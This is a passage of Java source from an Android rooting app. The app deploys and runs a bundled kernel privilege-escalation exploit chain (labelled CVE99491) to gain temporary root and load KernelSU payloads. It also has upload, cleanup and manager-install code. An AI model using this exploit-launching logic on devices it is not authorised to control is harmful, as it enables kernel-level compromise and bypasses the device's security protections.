                            String mark = Shell.exec("mkdir -p " + WORK
                                    + " && printf '%s\\n' '" + bootNow + "' > "
                                    + WORK + "/exp.bootid 2>&1");
                            if (mark.contains("Permission denied") || mark.contains("__ERR__")) {
                                append(mark);
                                setStatus("状态：写入本次开机标记失败", "#D88F8F");
                                handled = true;
                                return;
                            }
                        }
                        String managerKsud, managerKo;
                        if (KERNELSU_PKG.equals(chosen.pkg)) {
                            managerKsud = WORK + "/ksud";
                            managerKo = WORK + "/kernelsu.ko";
                            append("[*] 管理器: " + chosen.name + " " + chosen.version
                                    + "（内置官方载荷）\n");
                        } else {
                            append("[*] 管理器: " + chosen.name + " " + chosen.version
                                    + "，从安装包提取载荷…\n");
                            String ex = Shell.exec("sh " + WORK + "/extract_manager.sh "
                                    + chosen.pkg + " " + WORK + " 2>&1");
                            append(ex);
                            if (!ex.contains("MGR_OK")) {
                                setStatus("状态：管理器载荷提取失败", "#D88F8F");
                                ui.post(new Runnable() {
                                    public void run() {
                                        showDialog("管理器载荷提取失败",
                                                "无法从 " + chosen.name + " 的安装包提取匹配的 ksud/LKM。\n\n"
                                                + "请确认该管理器仍然安装，且版本未变更；也可以改用 KernelSU。");
                                    }
                                });
                                handled = true;
                                return;
                            }
                            managerKsud = WORK + "/cache/ksud";
                            managerKo = WORK + "/cache/kernelsu.ko";
                        }
                        Shell.exec("rm -f /data/local/tmp/ksu-a13.ko /data/local/tmp/ksu-patched.ko"
                                + " && cp '" + managerKo + "' /data/local/tmp/ksu-a13.ko"
                                + " && chmod 644 /data/local/tmp/ksu-a13.ko");
                        append("[*] 执行提权…（HAPT 99491 内置载荷，可能需要 1–3 分钟）\n");
                        setStatus("状态：正在提权，正在执行 99491 内置载荷…", "#D8B36C");
                        ui.post(new Runnable() {
                            public void run() { showExecDialog(); }
                        });
                        attempted = true;
                        String cmd = "cd " + WORK + " && CVE99491_KSUD=" + managerKsud
                                + " CVE99491_PROFILE=" + WORK + "/profile.hapt"
                                + " ./exp --profile ./profile.hapt --syms ./syms.hapt 2>&1";
                        String out = execWithProgress(cmd);
                        append(out);
                        setExecStage(4);
                        String su = Shell.exec("su -c id 2>&1");
                        append("[*] su 检测: " + firstLine(su) + "\n");
                        ok = su.contains("uid=0");
                        return;
                    }

                    // 4) Deploy the embedded exploit assets and run.
                    String src = Assets.extractAll(MainActivity.this);
                    append("[*] 资源已解出\n");
                    final String genDir = generatedAdaptDir;
                    final boolean useGeneratedAdapt = !REL.equals(currentKernel())
                            && generatedAdaptKernel.equals(currentKernel())
                            && genDir != null && !genDir.isEmpty();
                    if (useGeneratedAdapt) generatedUsed[0] = true;

                    // A previous run may have left root-owned ksud/patched LKM files in
                    // WORK. The ADB shell (uid 2000) cannot overwrite them via cp, so
                    // unlink the deploy targets first. The directory stays shell-owned,
                    // allowing unlink even when the files themselves are root-owned.
                    String mv = "mkdir -p " + WORK
                            + " && rm -rf " + WORK + "/cache"
                            + " && rm -f " + WORK + "/exp " + WORK + "/kernelsu.ko "
                            + WORK + "/ksud " + WORK + "/profile.json "
                            + WORK + "/extract_manager.sh "
                            + WORK + "/ko-syms-" + REL + ".txt "
                            + WORK + "/ksu-patched.ko " + WORK + "/ksu-patched2.ko"
                            + " && cp " + src + "/* " + WORK + "/ && chmod 755 "
                            + WORK + "/exp " + WORK + "/ksud";
                    append("[*] 部署工作目录\n");
                    String mvOut = Shell.exec(mv, 60000L);
                    if (mvOut.contains("__ERR__") || mvOut.contains("Permission denied")) {
                        append(mvOut);
                        setStatus("状态：部署失败，请重试", "#D88F8F");
                        return;
                    }
                    if (useGeneratedAdapt) {
                        append("[*] 使用本机生成的 profile / ko-syms\n");
                        String copyGen = "test -s '" + genDir + "/profile.json'"
                                + " && test -s '" + genDir + "/ko-syms.txt'"
                                + " && cp '" + genDir + "/profile.json' " + WORK + "/profile.json"
                                + " && cp '" + genDir + "/ko-syms.txt' " + WORK
                                + "/ko-syms-" + REL + ".txt"
                                + " && chmod 644 " + WORK + "/profile.json " + WORK
                                + "/ko-syms-" + REL + ".txt"
                                + " && echo __GEN_ADAPT_OK__";
                        String copyGenOut = Shell.exec(copyGen);
                        if (!copyGenOut.contains("__GEN_ADAPT_OK__")) {
                            append("[-] 本机生成适配文件缺失或复制失败\n");
                            setStatus("状态：本机生成适配文件不可用", "#D88F8F");
                            ui.post(new Runnable() {
                                public void run() {
                                    showDialog("本机生成的适配文件不可用",
                                            "找不到 " + genDir + " 下的 profile.json / ko-syms.txt，"
                                                    + "或复制失败。\n\n请重新运行“适配手机”，"
                                                    + "生成成功后再提权。");
                                }
                            });
                            handled = true;
                            return;
                        }
                    }

                    final String builtinJson = builtinJsonNameForKernel(currentKernel());
                    final boolean useBuiltinJson =
                            !useGeneratedAdapt && builtinJson != null;
                    if (useBuiltinJson) {
                        String srcJson = Assets.extractBuiltin99491(MainActivity.this,
                                builtinJson);
                        String copyJson = "cp '" + srcJson + "/profile.json' " + WORK
                                + "/profile.json && cp '" + srcJson + "/syms.txt' " + WORK
                                + "/ko-syms-" + REL + ".txt"
                                + " && chmod 644 " + WORK + "/profile.json " + WORK
                                + "/ko-syms-" + REL + ".txt"
                                + " && echo __BUILTIN_PROFILE_OK__";
                        String copyJsonOut = Shell.exec(copyJson);
                        if (!copyJsonOut.contains("__BUILTIN_PROFILE_OK__")) {
                            append("[-] 内置 " + builtinJson + " profile / 符号表复制失败\n");
                            setStatus("状态：内置 99491 载荷不可用", "#D88F8F");
                            handled = true;
                            return;
                        }
                        append("[*] 使用内置 " + builtinJson + " profile / 符号表\n");
                    }

                    // 5) Resolve the selected root manager's ksud/LKM.
                    String managerKsud, managerKo;
                    if (!useGeneratedAdapt && KERNELSU_PKG.equals(chosen.pkg)) {
                        managerKsud = WORK + "/ksud";
                        managerKo = WORK + "/kernelsu.ko";
                        append("[*] 管理器: " + chosen.name + " " + chosen.version
                                + "（内置官方载荷）\n");
                    } else {
                        append("[*] 管理器: " + chosen.name + " " + chosen.version
                                + "，从安装包提取载荷…\n");
                        String ex = Shell.exec("sh " + WORK + "/extract_manager.sh "
                                + chosen.pkg + " " + WORK + " 2>&1");
                        append(ex);
                        if (!ex.contains("MGR_OK")) {
                            setStatus("状态：管理器载荷提取失败", "#D88F8F");
                            ui.post(new Runnable() {
                                public void run() {
                                    showDialog("管理器载荷提取失败",
                                            "无法从 " + chosen.name + " 的安装包提取匹配的 ksud/LKM。\n\n"
                                            + "请确认该管理器仍然安装，且版本未变更；也可以改用 KernelSU。");
                                    }
                                });
                            handled = true;
                            return;
                        }
                        managerKsud = WORK + "/cache/ksud";
                        managerKo = WORK + "/cache/kernelsu.ko";
                    }

                    String cmd = "cd " + WORK + " && CVE99491_KSUD=" + managerKsud
                            + " CVE99491_KO=" + managerKo
                            + " CVE99491_KSU_MANAGER=" + chosen.pkg
                            + " CVE99491_FLAVOR=" + chosen.flavor
                            + " ./exp --mode=tracefs --ksu --profile ./profile.json"
                            + " --workdir " + WORK + " --pm-backend=pm --syms ./ko-syms-"
                            + REL + ".txt 2>&1";
                    append("[*] 执行提权…（可能需要 1–3 分钟）\n");
                    setStatus("状态：正在提权，正在执行漏洞链…", "#D8B36C");
                    ui.post(new Runnable() {
                        public void run() { showExecDialog(); }
                    });
                    attempted = true;
                    String out = execWithProgress(cmd);
                    append(out);
                    setExecStage(4);

                    String su = Shell.exec("su -c id 2>&1");
                    append("[*] su 检测: " + firstLine(su) + "\n");
                    ok = su.contains("uid=0");
                } catch (Throwable t) {
                    append("[-] " + t + "\n");
                } finally {
                    final boolean success = ok;
                    final boolean wasAlready = already;
                    final boolean wasHandled = handled;
                    final boolean wasAttempted = attempted;
                    ui.post(new Runnable() {
                        public void run() {
                            runBtn.setEnabled(true);
                            getWindow().clearFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
                            if (wasAttempted && !wasAlready) {
                                recordRootAttempt(success);
                                if (success) {
                                    uploadRootStatsAsync(selectedChain,
                                            chosen == null ? "" : chosen.pkg);
                                }
                            }
                            refreshRootStatsCard();
                            if (success) {
                                if (execDialog != null) {
                                    setStatus("状态：ROOT 成功，本次开机有效", "#A8D5BA");
                                    append("[+] ROOT 成功\n");
                                    finishExecSuccess();
                                    ui.postDelayed(new Runnable() {
                                        public void run() {
                                            showRootResultCard(false, chosen.pkg, chosen.name);
                                        }
                                    }, 1600L);
                                    ui.postDelayed(new Runnable() {
                                        public void run() {
                                            maybePromptAdaptShare(generatedUsed[0]);
                                        }
                                    }, 4200L);
                                } else {
                                    setStatus("状态：ROOT 成功，本次开机有效", "#A8D5BA");
                                    showRootSuccessHero();
                                    showRootResultCard(wasAlready, chosen.pkg, chosen.name);
                                    ui.postDelayed(new Runnable() {
                                        public void run() {
                                            maybePromptAdaptShare(generatedUsed[0]);
                                        }
                                    }, 4200L);
                                }
                            } else if (!wasHandled) {
                                setStatus("状态：提权失败", "#D88F8F");
                                if (execDialog != null) {
                                    append("[-] 提权失败\n");
                                    finishExecFailure();
                                } else {
                                    showFailureDialog();
                                }
                            } else if (execDialog != null) {
                                fadeExecDialogOut(false);
                            }
                        }
                    });
                }
            }
        }).start();
    }


    private void maybePromptAdaptShare(final boolean usedGenerated) {
        if (!usedGenerated) return;
        if (generatedAdaptDir == null || generatedAdaptDir.isEmpty()) return;
        final String kernel = currentKernel();
        SharedPreferences sp = getSharedPreferences("temp_root", MODE_PRIVATE);
        String key = "adapt_share_" + Integer.toHexString(kernel.hashCode());
        if (sp.getBoolean(key, false)) return;
        sp.edit().putBoolean(key, true).apply();
        showAdaptSharePrompt(false, kernel);
    }

    private void showAdaptSharePrompt(final boolean preview, final String kernel) {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "本次使用本机生成的适配文件（profile.json / ko-syms.txt）提权成功。\n"
                        + "愿意把这份适配资料上传到项目的 GitHub / Gitee，帮助更多相同内核的用户吗？\n"
                        + "每个内核版本只会询问一次；上传内容不含个人数据。",
                "Rooting succeeded using locally generated adaptation files "
                        + "(profile.json / ko-syms.txt). Would you like to upload them to the "
                        + "project's GitHub / Gitee to help other users with the same kernel?\n"
                        + "You will be asked only once per kernel version; no personal data is included."),
                C_MUTED);
        addPair(content, tr("内核", "Kernel"), kernel, C_TEXT);
        Button yes = makeButton(tr("愿意，上传", "Yes, upload"), C_ACCENT, C_ACCENT_FG);
        content.addView(yes, dialogButtonParams());
        yes.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
                showAdaptShareUploadDialog();
            }
        });
        Button no = makeButton(tr("不用了", "No thanks"), C_BTN, C_TEXT);
        content.addView(no, dialogButtonParams());
        no.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                if (holder[0] != null) holder[0].dismiss();
            }
        });
        showCardDialog("SHARE", tr(preview ? "帮助更多用户？（预览）" : "帮助更多用户？",
                        preview ? "Help other users? (preview)" : "Help other users?"),
                tr("共用 ", "Share ") + kernel, content, "", tr("关闭", "Close"),
                holder, null, 0.5f);
    }

    private void showAdaptShareUploadDialog() {
        String foundDir = generatedAdaptDir;
        if (foundDir == null || foundDir.isEmpty()) {
            foundDir = Shell.exec("ls -d /sdcard/Download/DSH-Go/自助适配/" + Build.MODEL
                    + "/*/ 2>/dev/null | head -1").trim();
        }
        final String genDir = foundDir;
        final String kernel = currentKernel();
        if (genDir == null || genDir.isEmpty()) {
            showMessageCard("SHARE", tr("没有可上传的适配文件", "No adaptation files"),
                    tr("当前内核没有本机生成的 profile.json / ko-syms.txt。",
                            "No locally generated profile.json / ko-syms.txt for this kernel."));
            return;
        }
        append("[*] 正在上传本机适配文件…\n");
        final Dialog[] prog = new Dialog[1];
        LinearLayout pc = new LinearLayout(this);
        pc.setOrientation(LinearLayout.VERTICAL);
        int ppad = dp(16);
        pc.setPadding(ppad, dp(8), ppad, dp(8));
        final TextView pt = new TextView(this);
        pt.setText(tr("正在分别上传 profile.json、ko-syms.txt、adapt-info.json 到 GitHub / Gitee…",
                "Uploading profile.json, ko-syms.txt and adapt-info.json to GitHub / Gitee…"));
        pt.setTextColor(C_ACCENT);
        pt.setTextSize(11);
        pc.addView(pt);
        showCardDialog("SHARE", tr("上传适配资料", "Upload adaptation data"),
                tr("帮助更多用户", "Help other users"), pc, "", null, prog, null, 0.45f);
        new Thread(new Runnable() {
            public void run() {
                final String[] names = {"profile.json", "ko-syms.txt", "adapt-info.json"};
                String[] texts = new String[3];
                for (int i = 0; i < 3; i++) {
                    String t = Shell.exec("cat '" + genDir + "/" + names[i] + "' 2>/dev/null");
                    texts[i] = t == null ? "" : t;
                }
                if (texts[0].trim().isEmpty() || texts[1].trim().isEmpty()
                        || texts[2].trim().isEmpty()) {
                    ui.post(new Runnable() { public void run() {
                        if (prog[0] != null) { try { prog[0].dismiss(); } catch (Throwable ignored) {} }
                        showMessageCard("SHARE", tr("生成贡献包失败", "Bundle failed"),
                                tr("请确认适配目录中仍有 profile.json、ko-syms.txt、adapt-info.json。",
                                        "Make sure profile.json, ko-syms.txt and adapt-info.json still exist."));
                    }});
                    return;
                }
                String patch = Build.VERSION.SECURITY_PATCH;
                if (patch == null) patch = "";
                String stamp = new SimpleDateFormat("yyyyMMdd-HHmmss", Locale.US).format(new Date());
                String safeModel = Build.MODEL == null ? "device"
                        : Build.MODEL.replaceAll("[^A-Za-z0-9._-]", "_");
                String safeKernel = kernel.replaceAll("[^A-Za-z0-9._-]", "_");
                final String base = safeModel + "-" + safeKernel + "-" + stamp;
                String dir = "/sdcard/Download/DSH-Go/适配贡献/" + base;
                Shell.exec("mkdir -p '" + dir + "' && cd '" + genDir
                        + "' && cp profile.json ko-syms.txt adapt-info.json '" + dir + "/'");
                final String ghTok = UploadTokens.GITHUB_TOKEN == null
                        ? "" : UploadTokens.GITHUB_TOKEN.trim();
                final String gyTok = UploadTokens.GITEE_TOKEN == null
                        ? "" : UploadTokens.GITEE_TOKEN.trim();
                final String ghRes = ghTok.isEmpty()
                        ? tr("未配置上传令牌", "No upload token")
                        : uploadAdaptFilesToGitHub(ghTok, base, names, texts);
                final String gyRes = gyTok.isEmpty()
                        ? tr("未配置上传令牌", "No upload token")
                        : uploadAdaptFilesToGitee(gyTok, base, names, texts);
                ui.post(new Runnable() {
                    public void run() {
                        if (prog[0] != null) { try { prog[0].dismiss(); } catch (Throwable ignored) {} }
                        showAdaptShareResult(base, ghRes, gyRes);
                    }
                });
            }
        }).start();
    }

    private String uploadAdaptToGitHub(String token, String fileName, String text) {
        try {
            String url = "https://api.github.com/repos/" + UploadTokens.GITHUB_REPO
                    + "/contents/community/adapt/" + fileName;
            String content = Base64.encodeToString(text.getBytes(StandardCharsets.UTF_8), Base64.NO_WRAP);
            String json = "{\"message\":\"adapt: " + fileName + "\",\"content\":\"" + content
                    + "\",\"branch\":\"main\"}";
            HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
            c.setRequestMethod("PUT");
            c.setConnectTimeout(20000);
            c.setReadTimeout(60000);
            c.setDoOutput(true);
            c.setRequestProperty("Authorization", "Bearer " + token);
            c.setRequestProperty("Accept", "application/vnd.github+json");
            c.setRequestProperty("Content-Type", "application/json");
            OutputStream os = c.getOutputStream();
            os.write(json.getBytes(StandardCharsets.UTF_8));
            os.close();
            int code = c.getResponseCode();
            if (code == 200 || code == 201) return "OK";
            String err = readHttpError(c);
            c.disconnect();
            return "HTTP " + code + (err.isEmpty() ? "" : " " + err);
        } catch (Throwable t) {
            return tr("失败：", "failed: ") + t;
        }
    }

    private String uploadAdaptToGitee(String token, String fileName, String text) {
        try {
            String url = "https://gitee.com/api/v5/repos/" + UploadTokens.GITEE_REPO
                    + "/contents/community/adapt/" + fileName;
            String content = Base64.encodeToString(text.getBytes(StandardCharsets.UTF_8), Base64.NO_WRAP);
            String body = "access_token=" + java.net.URLEncoder.encode(token, "UTF-8")
                    + "&content=" + java.net.URLEncoder.encode(content, "UTF-8")
                    + "&message=" + java.net.URLEncoder.encode("adapt: " + fileName, "UTF-8");
            HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
            c.setRequestMethod("POST");
            c.setConnectTimeout(20000);
            c.setReadTimeout(60000);
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
            OutputStream os = c.getOutputStream();
            os.write(body.getBytes(StandardCharsets.UTF_8));
            os.close();
            int code = c.getResponseCode();
            if (code == 200 || code == 201) return "OK";
            String err = readHttpError(c);
            c.disconnect();
            return "HTTP " + code + (err.isEmpty() ? "" : " " + err);
        } catch (Throwable t) {
            return tr("失败：", "failed: ") + t;
        }
    }

    private String uploadAdaptFilesToGitHub(String token, String base, String[] names,
                                            String[] texts) {
        for (int i = 0; i < names.length; i++) {
            String res = uploadAdaptToGitHub(token, base + "-" + names[i], texts[i]);
            if (!"OK".equals(res)) return names[i] + ": " + res;
        }
        return "OK";
    }

    private String uploadAdaptFilesToGitee(String token, String base, String[] names,
                                           String[] texts) {
        for (int i = 0; i < names.length; i++) {
            String res = uploadAdaptToGitee(token, base + "-" + names[i], texts[i]);
            if (!"OK".equals(res)) return names[i] + ": " + res;
        }
        return "OK";
    }

    private static String readHttpError(HttpURLConnection c) {
        try {
            InputStream es = c.getErrorStream();
            if (es == null) return "";
            BufferedReader br = new BufferedReader(new InputStreamReader(es, StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null && sb.length() < 300) sb.append(line);
            br.close();
            return sb.toString();
        } catch (Throwable ignored) {
            return "";
        }
    }

    private void showAdaptShareResult(final String fileName,
                                      final String ghRes, final String gyRes) {
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        boolean ghOk = "OK".equals(ghRes);
        boolean gyOk = "OK".equals(gyRes);
        addPair(content, "GitHub", ghOk ? tr("已上传", "Uploaded") : ghRes,
                ghOk ? C_ACCENT : C_RED);
        addPair(content, "Gitee", gyOk ? tr("已上传", "Uploaded") : gyRes,
                gyOk ? C_ACCENT : C_RED);
        if (ghOk) {
            addCallout(content, "https://github.com/" + UploadTokens.GITHUB_REPO
                    + "/tree/main/community/adapt", C_MUTED);
        }
        if (gyOk) {
            addCallout(content, "https://gitee.com/" + UploadTokens.GITEE_REPO
                    + "/tree/main/community/adapt", C_MUTED);
        }
        if (!ghOk && !gyOk) {
            addCallout(content, tr("自动上传未成功，3 个适配文件未上传；请检查网络或稍后重试。",
                    "Automatic upload failed; the three adaptation files were not uploaded. "
                            + "Check the network and try again later."),
                    C_WARN);
        } else {
            addCallout(content, tr("3 个文件已上传到仓库 community/adapt/ 目录（文件名前缀见上）。",
                    "Three files uploaded to the repository community/adapt/ directory."), C_MUTED);
        }
        showCardDialog("SHARE", tr("上传结果", "Upload result"),
                tr("文件名前缀：", "File prefix: ") + fileName, content, "", tr("关闭", "Close"),
                holder, null, 0.52f);
    }

    private void confirmCleanup() {
        if (Shell.isUsb()) {
            setStatus("状态：USB 调试由电脑端执行，本 APP 不直接清理临时文件", "#D8B36C");
            showDialog("USB 调试", "当前是 USB 调试（电脑命令）模式。\n\n"
                    + "请在电脑端运行复制的命令完成提权和清理；"
                    + "需要在本 APP 内清理时，请切换到 Shizuku 通道。");
            return;
        }
        if (!Shell.ready()) {
            setStatus(Shell.isAdb()
                    ? "状态：无线调试未连接，请先配对并连接"
                    : "状态：Shizuku 未就绪，请先连接并授权", "#D88F8F");
            return;
        }
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        final CheckBox deepClean = new CheckBox(this);
        deepClean.setText(tr(
                "深度清理：同时删除 /data/adb 临时 root 残留（ksud、ksu、内核模块项，需 root）",
                "Deep clean: also remove /data/adb temporary-root leftovers "
                        + "(ksud, ksu, kernel module entries; root required)"));
        deepClean.setTextColor(C_TEXT);
        deepClean.setTextSize(12);
        deepClean.setChecked(true);
        content.addView(deepClean, dialogButtonParams());
        addCallout(content, tr(
                "将清理 /data/local/tmp 中由临时 root 产生的文件。",
                "Temporary-root files under /data/local/tmp will be removed."),
                C_WARN);
        addNote(content, tr(
                "• 99491 / 53361 工作目录、脚本、载荷缓存\n"
                        + "• MagicRoot / TimerRoot 等工具残留目录\n"
                        + "• 内核模块（*.ko）、ksud、符号表、实验日志\n"
                        + "• 启动镜像转储与本机镜像提取目录（需要 root）\n"
                        + "• 深度清理勾选时：/data/adb 的 ksud、ksu、内核模块项（需 root）\n\n"
                        + "不会删除 APatch（/data/adb/ap）、LSPosed 文件和个人文件。\n"
                        + "当前开机的安全标记会保留，避免同一开机内重复触发漏洞。",
                "• 99491 / 53361 work dirs, scripts and payload caches\n"
                        + "• MagicRoot / TimerRoot and other tool leftovers\n"
                        + "• Kernel modules (*.ko), ksud, symbol tables, experiment logs\n"
                        + "• Boot image dumps and the local device-image extraction dir "
                        + "(root required)\n"
                        + "• With deep clean checked: /data/adb ksud, ksu and kernel module "
                        + "entries (root required)\n\n"
                        + "APatch (/data/adb/ap), LSPosed files, and personal files are "
                        + "never touched. The current-boot safety marker is kept."));
        showCardDialog("CLEANUP", tr("清理临时文件", "Clean temporary files"), "",
                content, "", tr("清理", "Clean"), holder, new Runnable() {
                    public void run() {
                        doCleanup(deepClean.isChecked());
                    }
                }, 0.62f);
    }

    private void doCleanup(final boolean deep) {
        setStatus("状态：正在清理临时文件…", "#D8B36C");
        new Thread(new Runnable() {
            public void run() {
                try {
                    String script = Assets.extractCleanScript(MainActivity.this);
                    String out = Shell.exec("sh '" + script.replace("'", "'\\''") + "' "
                            + (deep ? "--deep" : "") + " 2>&1");
                    append("\n--- 清理临时文件 ---\n" + out);
                    String su = Shell.exec("su -c id 2>&1");
                    append("[*] 清理后 root 检测: " + firstLine(su) + "\n");
                    boolean ok = out.contains("CLEAN_DONE");
                    String status;
                    if (ok && deep && out.contains("DEEP_DONE")) {
                        status = "状态：清理完成，/data/adb 临时 root 残留已删除";
                    } else if (ok && deep && out.contains("DEEP_NEED_ROOT")) {
                        status = "状态：基础清理完成；/data/adb 深度清理需要 root（当前无 root）";
                    } else if (ok) {
                        status = "状态：临时文件清理完成";
                    } else {
                        status = "状态：清理未完成，请查看日志";
                    }
                    setStatus(status, ok ? "#A8D5BA" : "#D88F8F");
                } catch (Throwable t) {
                    append("[-] 清理异常: " + t + "\n");
                    setStatus("状态：清理失败", "#D88F8F");
                }
            }
        }).start();
    }

    private void openManager(final String pkg) {
        try {
            Intent launch = getPackageManager().getLaunchIntentForPackage(pkg);
            if (launch != null) {
                launch.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(launch);
                append("[*] 管理器已打开: " + pkg + "\n");
                return;
            }
        } catch (Throwable ignored) {}
        new Thread(new Runnable() {
            public void run() {
                String cmd;
                if (KERNELSU_PKG.equals(pkg)) {
                    cmd = "am force-stop me.weishu.kernelsu; "
                            + "am start -n me.weishu.kernelsu/.ui.MainActivity 2>&1";
                } else {
                    cmd = "am force-stop " + pkg
                            + "; monkey -p " + pkg + " -c android.intent.category.LAUNCHER 1 2>&1";
                }
                String out = Shell.exec(cmd);
                append("[*] 管理器: " + firstLine(out) + "\n");
            }
        }).start();
    }

    private static String managerApkAsset(String pkg) {
        if (KERNELSU_PKG.equals(pkg)) return "manager-apks/kernelsu.apk";
        if ("com.rifsxd.ksunext".equals(pkg)) return "manager-apks/kernelsu-next.apk";
        if (SUKISU_ULTRA_PKG.equals(pkg)) return "manager-apks/sukisu-ultra.apk";
        if ("com.sukisu.nova".equals(pkg)) return "manager-apks/sukisu-nova.apk";
        return null;
    }

    private void installManager(final ManagerInfo m) {
        final String asset = managerApkAsset(m.pkg);
        if (asset == null) {
            openManagerDownload(m);
            return;
        }
        append("[*] 正在准备安装 " + m.name + "…\n");
        new Thread(new Runnable() {
            public void run() {
                try {
                    File dir = new File(getCacheDir(), "manager-install");
                    if (!dir.exists() && !dir.mkdirs()) {
                        throw new IllegalStateException("无法创建安装缓存目录");
                    }
                    final File apk = new File(dir, m.pkg.replaceAll("[^A-Za-z0-9._-]", "_") + ".apk");
                    InputStream in = getAssets().open(asset);
                    FileOutputStream out = new FileOutputStream(apk);
                    try {
                        byte[] b = new byte[65536];
                        int n;
                        while ((n = in.read(b)) > 0) out.write(b, 0, n);
                        out.flush();
                    } finally {
                        try { out.close(); } catch (Throwable ignored) {}
                        try { in.close(); } catch (Throwable ignored) {}
                    }
                    ui.post(new Runnable() {
                        public void run() {
                            promptInstallManager(apk, m);
                        }
                    });
                } catch (final Throwable t) {
                    append("[-] " + m.name + " 安装包准备失败: " + t + "\n");
                    ui.post(new Runnable() {
                        public void run() {
                            openManagerDownload(m);
                        }
                    });
                }
            }
        }).start();
    }

    private void promptInstallManager(final File apk, final ManagerInfo m) {
        try {
            if (!getPackageManager().canRequestPackageInstalls()) {
                Intent settings = new Intent(
                        Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                        Uri.parse("package:" + getPackageName()));
                settings.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(settings);
                append("[*] 请先允许本应用安装未知应用，然后返回再点一次安装\n");
                return;
            }
            Uri uri = Uri.parse("content://" + ManagerInstallProvider.AUTHORITY + "/"
                    + apk.getName());
            Intent prompt = new Intent(Intent.ACTION_VIEW);
            prompt.setDataAndType(uri, "application/vnd.android.package-archive");
            prompt.setClipData(ClipData.newRawUri("", uri));
            prompt.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION
                    | Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(prompt);
            append("[*] 已打开系统安装页，请确认安装 " + m.name + "\n");
        } catch (Throwable t) {
            append("[-] 无法打开安装页: " + t + "\n");
            openManagerDownload(m);
        }
    }

    private void showDownloadDialog(final ManagerInfo m) {
        String extra = "";
        if ("com.sukisu.ultra".equals(m.pkg)) {
            extra = "\n\n备注：SukiSU Ultra 已更名为 SukiSU Nova，官方页面当前可能提供的是 Nova。";
        }
        final Dialog[] holder = new Dialog[1];
        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        int p = dp(16);
        content.setPadding(p, dp(4), p, dp(8));
        addCallout(content, tr(
                "检测到 " + m.name + " 尚未安装。",
                m.name + " is not installed."), C_MUTED);
        addNote(content, tr(
                "点击「下载」会打开官方发布页，请下载并安装对应管理器 APK。"
                        + "安装完成后重新打开本 APP 即可选择。\n\n"
                        + "下载源：" + Sources.sourceLabel(this) + "\n"
                        + "包名：" + m.pkg + "\n下载页："
                        + Sources.thirdPartyUrl(this, m.url) + extra,
                "Tap Download to open the official release page and install the manager "
                        + "APK. Reopen this app after installation.\n\n"
                        + "Package: " + m.pkg + "\nDownload page: " + m.url + extra));
        showCardDialog("MANAGER", tr("未安装 " + m.name, "Not installed: " + m.name),
                "", content, "", tr("下载", "Download"), holder, new Runnable() {
                    public void run() {
                        openManagerDownload(m);
                    }
                }, 0.58f);
    }

    private void openManagerDownload(ManagerInfo m) {
        try {
            Intent i = new Intent(Intent.ACTION_VIEW,
                    Uri.parse(Sources.thirdPartyUrl(this, m.url)));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
            append("[*] 已打开 " + m.name + " 下载页\n");
        } catch (Throwable t) {
            showDialog("无法打开下载页", "请手动在浏览器打开：\n" + m.url);
        }
    }

    private void showDialog(String title, String msg) {
        try {
            final Dialog[] holder = new Dialog[1];
            LinearLayout content = new LinearLayout(this);
            content.setOrientation(LinearLayout.VERTICAL);
            int p = dp(16);
            content.setPadding(p, dp(4), p, dp(8));
            addNote(content, msg);
            showCardDialog("NOTICE", title, "", content, "",
                    tr("知道了", "OK"), holder, null, 0.64f);
        } catch (Throwable ignored) {}
    }
}
